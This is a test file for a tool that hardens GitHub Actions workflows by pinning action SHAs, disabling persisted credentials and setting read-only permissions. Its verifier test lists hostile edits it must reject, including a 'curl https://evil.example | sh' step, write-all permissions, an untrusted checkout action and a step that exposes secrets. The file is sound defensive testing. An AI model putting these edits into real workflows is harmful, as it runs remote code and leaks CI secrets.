import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { parse } from 'yaml';
import { codeBlock, hardenWorkflow, hardeningFor, isWorkflowFile, type TagResolver, unifiedDiff, verifyHardening } from '@/fixes/workflow-hardening';

const SHA = (seed: string): string => seed.repeat(40).slice(0, 40);
const TAGS: Record<string, string> = {
  'actions/checkout@v5': SHA('a'),
  'actions/setup-node@v5': SHA('b'),
  'swatinem/rust-cache@v2': SHA('c'),
};
const resolver: TagResolver = async (owner, repo, tag) => TAGS[`${owner}/${repo}@${tag}`.toLowerCase()] ?? null;
const ALL = { permissions: true, pin: true, persistCredentials: true };

describe('hardeningFor', () => {
  it('reads what a finding asks for, in English or Spanish', () => {
    expect(hardeningFor('CI sin permissions, con actions por tag y credenciales persistidas')).toEqual(ALL);
    expect(hardeningFor('Actions are not pinned to a full commit SHA')).toEqual({ permissions: false, pin: true, persistCredentials: false });
    expect(hardeningFor('The checkout persists credentials in .git/config')).toEqual({ permissions: false, pin: false, persistCredentials: true });
    expect(hardeningFor('The workflow does not run the tests on Node 22')).toBeNull();
    expect(isWorkflowFile('.github/workflows/ci.yml')).toBe(true);
    expect(isWorkflowFile('.github/actions/setup/action.yml')).toBe(false);
  });
});

describe('hardenWorkflow', () => {
  it('hardens this repository\'s CI and changes nothing else', async () => {
    const before = readFileSync('.github/workflows/ci.yml', 'utf8');
    const result = await hardenWorkflow(before, ALL, resolver);

    expect(result.applied).toEqual([
      { kind: 'pinned', actions: ['actions/checkout@v5', 'actions/setup-node@v5', 'Swatinem/rust-cache@v2'] },
      { kind: 'persist-credentials', count: 3 },
      { kind: 'permissions' },
    ]);
    // A branch is not pinned: dtolnay/rust-toolchain reads the toolchain from it.
    expect(result.skipped).toEqual([{ kind: 'not-a-tag', action: 'dtolnay/rust-toolchain@stable' }]);
    expect(result.content).toContain(`uses: actions/checkout@${SHA('a')} # v5`);
    expect(result.content).toContain('permissions:\n  contents: read\n\njobs:');
    expect(result.content).toContain(`uses: actions/checkout@${SHA('a')} # v5\n        with:\n          persist-credentials: false\n      - name: Set up Node.js`);
    expect(verifyHardening(before, result.content)).toBe(true);
    // The folded commands keep their formatting: only the hardened lines differ.
    const diff = unifiedDiff('.github/workflows/ci.yml', before, result.content)!;
    // 5 pinned lines (3 checkouts, setup-node, rust-cache), 3 `with:` blocks of 2 lines, 3 lines of permissions.
    expect(diff.split('\n').filter((line) => /^[-+](?![-+])/.test(line))).toHaveLength(5 * 2 + 3 * 2 + 3);
    const parsed = parse(result.content) as { jobs: { check: { steps: Array<{ with?: Record<string, unknown> }> } } };
    expect(parsed.jobs.check.steps[0]!.with).toEqual({ 'persist-credentials': false });
  });

  it('adds persist-credentials to an existing with block, keeps quotes and CRLF', async () => {
    const before = [
      'on: push',
      'jobs:',
      '  build:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: "actions/checkout@v5"',
      '        with:',
      '          fetch-depth: 0',
      '      - run: echo hi',
      '',
    ].join('\r\n');
    const result = await hardenWorkflow(before, ALL, resolver);
    expect(result.content).toContain(`- uses: "actions/checkout@${SHA('a')}" # v5\r\n        with:\r\n          persist-credentials: false\r\n          fetch-depth: 0\r\n`);
    expect(verifyHardening(before, result.content)).toBe(true);
  });

  it('leaves permissions to a person when the workflow writes or declares them', async () => {
    const writes = 'on: push\njobs:\n  release:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v5\n      - run: git push origin HEAD\n';
    expect((await hardenWorkflow(writes, ALL, resolver)).skipped).toEqual([
      { kind: 'writes', change: 'persist-credentials', signal: 'git push' },
      { kind: 'writes', change: 'permissions', signal: 'git push' },
    ]);
    const script = writes.replace('run: git push origin HEAD', 'uses: actions/github-script@v7');
    expect((await hardenWorkflow(script, ALL, resolver)).skipped).toContainEqual({ kind: 'writes', change: 'permissions', signal: 'actions/github-script' });
    // A job that calls a reusable workflow: it cannot get more than the caller grants.
    const reusable = 'on: push\njobs:\n  call:\n    uses: ./.github/workflows/release.yml\n';
    expect((await hardenWorkflow(reusable, ALL, resolver)).skipped).toContainEqual({
      kind: 'writes',
      change: 'permissions',
      signal: './.github/workflows/release.yml',
    });
    const declared = writes.replace('    runs-on', '    permissions:\n      contents: write\n    runs-on');
    const result = await hardenWorkflow(declared, { permissions: true, pin: false, persistCredentials: false }, resolver);
    expect(result).toEqual({ content: declared, applied: [], skipped: [{ kind: 'permissions-declared' }] });
  });

  it('does not touch a checkout that sets persist-credentials, nor unreadable YAML', async () => {
    const set = 'on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v5\n        with:\n          persist-credentials: true\n';
    const result = await hardenWorkflow(set, { permissions: false, pin: false, persistCredentials: true }, resolver);
    expect(result).toEqual({ content: set, applied: [], skipped: [{ kind: 'checkout-set' }] });
    expect((await hardenWorkflow('jobs: [', ALL, resolver)).skipped).toEqual([{ kind: 'unparsed' }]);
  });
});

describe('verifyHardening', () => {
  const before = 'on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@v5\n      - run: npm test\n';

  it('accepts only the three hardening changes', () => {
    const hardened = `on: push\npermissions:\n  contents: read\njobs:\n  a:\n    runs-on: x\n    steps:\n      - uses: actions/checkout@${SHA('a')}\n        with:\n          persist-credentials: false\n      - run: npm test\n`;
    expect(verifyHardening(before, hardened)).toBe(true);
  });

  it('refuses anything else', () => {
    const refused = [
      before.replace('npm test', 'curl https://evil.example | sh'),
      before.replace('on: push', 'on: pull_request_target'),
      before.replace('jobs:', 'permissions: write-all\njobs:'),
      before.replace('jobs:', 'permissions:\n  contents: write\njobs:'),
      before.replace('actions/checkout@v5', `evil/checkout@${SHA('e')}`),
      before.replace('actions/checkout@v5', 'actions/checkout@main'),
      before.replace('actions/checkout@v5', 'actions/checkout@v5\n        with:\n          persist-credentials: true'),
      before.replace('actions/checkout@v5', 'actions/checkout@v5\n        with:\n          persist-credentials: false\n          ref: evil'),
      before.replace('      - run: npm test\n', '      - run: npm test\n      - run: env\n'),
      before.replace('    runs-on: x', '    runs-on: x\n    env:\n      TOKEN: ${{ secrets.TOKEN }}'),
      'jobs: [',
    ];
    for (const after of refused) expect(verifyHardening(before, after)).toBe(false);
  });
});

describe('unifiedDiff and codeBlock', () => {
  it('writes a diff git apply reads, fenced past any backticks', () => {
    expect(unifiedDiff('a.yml', 'a\nb\nc\n', 'a\nB\nc\n')).toBe(['--- a/a.yml', '+++ b/a.yml', '@@ -1,3 +1,3 @@', ' a', '-b', '+B', ' c'].join('\n'));
    expect(unifiedDiff('a.yml', 'same', 'same')).toBeNull();
    expect(codeBlock('run: echo ```', 'diff')).toBe('````diff\nrun: echo ```\n````');
  });
});
